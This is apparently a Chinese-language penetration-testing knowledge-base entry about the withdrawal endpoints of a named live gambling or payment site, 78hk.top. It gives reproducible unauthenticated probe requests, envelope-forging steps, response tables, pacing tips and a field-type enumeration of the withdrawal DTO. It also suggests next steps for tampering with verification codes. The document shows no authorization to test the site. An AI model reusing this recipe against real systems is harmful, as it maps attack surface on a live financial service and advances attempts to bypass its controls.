# 78hk.top /wps/transaction/withdraw（v1）与 /wps/v2/transaction/withdraw（v2）：Jackson 绑定早于会话门

> 来源：task#133 / finding_id 742（finding_checks.verdict=verified，findings.status=confirmed）
> **同端点互补条目 kb#725**：同一 v2 端点、带有效会话的 DTO 泄露（info-expose，只记 4 字段）。
> 本条增量 = **零凭据分支** + **v1 路径** + **完整门序实测** + **补全 groupId / verificationCode**。两条一起读，别互相套用。
> 同根因但不同端点/包，勿混用：kb#618 `/wps/member/transferUpline`（`com.tcg.gateway.to.request.TransferUplineTO`）、kb#698 `/lgw/crowdfunding/*`（`com.tcg.lgs.to.crowdfunding`）。

## 一句话

提现写面 v1 / v2 两个路径的请求体 Jackson（DO）绑定执行在 **会话过滤器之前**：
完全不带 `Authorization` 头，只凭匿名可取的 RSA 模数 + 站点自身 `{RSA,DES}` 信封，
服务端就会解析任意请求体，并在类型不匹配时回吐裸 Jackson 原文 ——
`com.tcg.gateway.to.request.WithdrawInfo` 类名、内部包路径、容器包装类，
以及 6 个字段的精确 Java 类型。

## 实测门序

```
加密门 (#652 encryption.required)
   → Jackson 绑定（无鉴权，本条缺陷位置）
   → 会话门 (#385 login.not.session)
   → 资金密码门 (#103)
   → 余额门 (#368)
```

三组对照支撑这个顺序（缺任一组都不能下结论）：

| 编号 | 条件 | 观测 | 证明 |
|---|---|---|---|
| 对照一 | 合规信封 + 类型错请求体 + **无 Authorization** | 400 / 247B（v1）、400 / 256B（v2）裸 Jackson 原文 | 服务端已执行绑定，此时尚未鉴权 |
| 对照二 | 合规信封 + **类型合法**请求体 + 无 Authorization | 401 / 87B `{"success":false,"errorCode":"login.not.session","message":"请先登入 (#385-…)"}` | 绑定通过后才轮到会话门 ⇒ 对照一的 400 来自鉴权之前 |
| 对照三 | 不带 `Encryption`/`X-RSA`（空体 `{}`） | 400 / 107B `{"errorCode":"encryption.required",...}` (#652) | 加密门位于整条门序最前 |

## 前置条件（零凭据）

1. **RSA 模数匿名可取**：`GET /wps/session/key/rsa?t=<毫秒时间戳>` → 200，256 字节十六进制模数（当轮公钥）。
2. **信封用站点自身前端代码生成**（别自己猜算法）：站点 `encrypt.js` / `build_env.js` 的 `{RSA,DES}` 方案 —
   - `Encryption` 头 = RSA 处理的对称密钥值（K 相关，按站点实现生成）；
   - `X-RSA` 头 = 当轮模数；
   - body = `{"value":"<base64(DES-ECB-Pkcs7(业务JSON, K))>"}`，**业务明文在信封内**。
3. 头族固定：`Merchant: <前端 bundle 硬编码租户码>` / `Device: web` / `Language: CN` / `Content-Type: application/json`。
4. **不要带 `Authorization`**（要复现"绑定早于会话门"就必须整字段删除；填随机值会引入其它分支，见失败原因 3）。
5. 不需要账号、不需要余额、不需要资金密码。

## 探针（逐发，单线程 ≥1.35s，`curl -s --noproxy '*' -4 -k -m 45`）

```
POST https://<target>/wps/transaction/withdraw          # v1；v2 换成 /wps/v2/transaction/withdraw
Merchant: <merchant>
Device: web
Language: CN
Content-Type: application/json
Encryption: <RSA 信封，按站点 encrypt.js 生成>
X-RSA: <当轮模数>
（无 Authorization）

{"value":"<DES 密文>"}          # 内层明文见下表
```

| 发次 | 路径 | 信封内明文（节选） | 观测 |
|---|---|---|---|
| S1 | v1 | `{"check":"v2","amount":{"x":1},"currency":"HKD","bankCardId":169427677,"password":"<REDACTED>"}` | 400 / 247B 裸原文：`Can not deserialize instance of java.math.BigDecimal out of START_OBJECT token ... (through reference chain: com.tcg.gateway.to.request.WithdrawInfo["amount"])`，容器侧 `[Soucommand execution validation: weblogic.servlet.internal.ServletInputStreamImpl@cd9e595; ...]` |
| S2 | v2 | 同上明文、同上头（仍无 Authorization） | 400 / 256B 同款裸原文，容器侧改为 `com.tcg.gateway.controller.core.BehaviorRequestWrapper$1@<hash>` |
| S3 | v1/v2 | 同信封但类型合法：`{"check":"v2","amount":100,"currency":"HKD","bankCardId":169427677,"password":"<REDACTED>"}` | **401 / 87B** `login.not.session` (#385) —— 双向对照 |
| S4 | v1/v2 | 不带信封、空体 `{}` | 400 / 107B `encryption.required` (#652) |
| S5 | v1 | 带自有会话，逐字段把标量换成 JSON 对象，各发一次 | 每次 400，裸原文指明该字段精确类型（见下表） |

**字段枚举结果（v1 / v2 完全一致，同一 DTO 定义）**

| 字段 | 精确 Java 类型 | 观测字节数 |
|---|---|---|
| `amount` | `java.math.BigDecimal` | 248B |
| `check` | `java.lang.String` | 242B |
| `bankCardId` | `java.lang.String` | 248B |
| `password` | `java.lang.String` | 246B |
| `groupId` | `java.lang.Integer` | 246B |
| `verificationCode` | `java.lang.String` | 254B |

`currency` 传对象被静默忽略 ⇒ 不在 DTO 内。
其中 `groupId` 与 `verificationCode` 为 kb#725 未记录的两个字段；`amount=BigDecimal`（可按小数/负数语义构造）、
`bankCardId=String`（前端展示为数字，服务端实为字符串）是与直觉相反、最影响后续构造的两条。

## 判据 / 证伪

- **命中**：HTTP 400 + 约 240~260 字节裸文本 + 含 `Can not deserialize instance of` + `reference chain: com.tcg.gateway.to.request.WithdrawInfo["<field>"]`。
- **不要被这串字样带偏**：`[Soucommand execution validation: ...; line: 1, column: N]` 是日志/过滤管道对
  `at [...]` 做关键词替换的显示产物（`Sou` + `command execution validation`），与命令执行无关。
- **证伪**（任一成立即停止投入）：
  1) 零凭据 + 类型错请求体返回 401 `#385`（而非裸 Jackson 原文）；
  2) 回显不含 `reference chain` / DTO 类名；
  3) 带会话的类型合法体不再落 `#368`。

## 失败时的常见原因

1. **信封不对**：`Encryption` / `X-RSA` 没按当轮模数生成 → 网关解不开 body，根本到不了绑定阶段（会看到 `#652`）。
2. **模数过期**：`X-RSA` 用上一轮模数 → 解密失败，同样是 `#652` 形态；每次实验前重取。
3. **多带了 `Authorization`**：本族只认**裸 token**（不加 `Bearer `）；且 `/wps/relay` 族对"缺失/空 Authorization 即跳过校验"有独立缺陷（kb#623），
   混入假 token 会把请求推到别的分支，导致误判"绑定在鉴权之后"。
4. **前缀/包混淆**：本条只覆盖 `/wps/transaction/*` 与 `/wps/v2/transaction/*`；
   `/wps/member/*` 与 `/lgw/*` 是另外的 DTO 包，结论不能互套。
5. **节奏**：该站对单会话敏感，`-4 -k --noproxy '*'`、单线程 ≥1.35s 实测稳定，别并发。

## 影响边界（如实标注，定级 low）

- 未取得任何数据回吐：无业务数据、无余额、无出款单；
- 未产生任何资金动作：带会话的合法体全部稳定停在 `#368` 余额门（余额 0）；
  `amount=-100 / 0` 被 `#766` 参数门拦下；尾斜杠载体落 `#543`；
  读面 `GET /wps/relay/MCSFE_getPaymentConfirmationList` 回 `{"success":true,"value":[]}` 空列表；
  余额前后回读 md5 逐字节同构（`c4c5da4e11f3`）；
- 因此本条是**资金写面上的鉴权门序缺陷 + 内部结构/容器指纹泄露**，不是可动账的绕过。

## 后续可延伸（假设，未验证）

拿到 6 字段契约后：`groupId` 疑似商户/组维度选择、`verificationCode` 疑似短信校验码 ——
二者是本条新增的暴露面，可逐字段补全后观察 errorCode 分叉，判断是否存在**服务端未强制校验**的验证码/组维度篡改；
补全时可用"未知键数量 + 错类型键位置 → 报错 column 递增"做 column 计数 oracle（方法见 kb#725）。

## 现场证据锚点

2026-11-09 14:35~14:50 UTC，Linux 跳板（`main-gray.ptr.network`），
`python3` + `curl 8.18.0`（`--noproxy '*' -4 -k -m 45`，单线程 `sleep ≥1.35s`）+ `node v20.18.1`（跑站点自身 `encrypt.js` / `build_env.js` 生成信封）；
工件 `/root/artex/data/tasks/133/i36995/`（`lib.py`、`build_env.js`、`step1~step6.py`、`results.jsonl` 39 发含每发 md5、`step2_dto.json` / `step4.json` / `step5.json`），可逐字节复核。
本任务未开启 HTTP 流量采集，`traffic_search(host=…)` 无记录，证据以落盘请求/响应原文为准。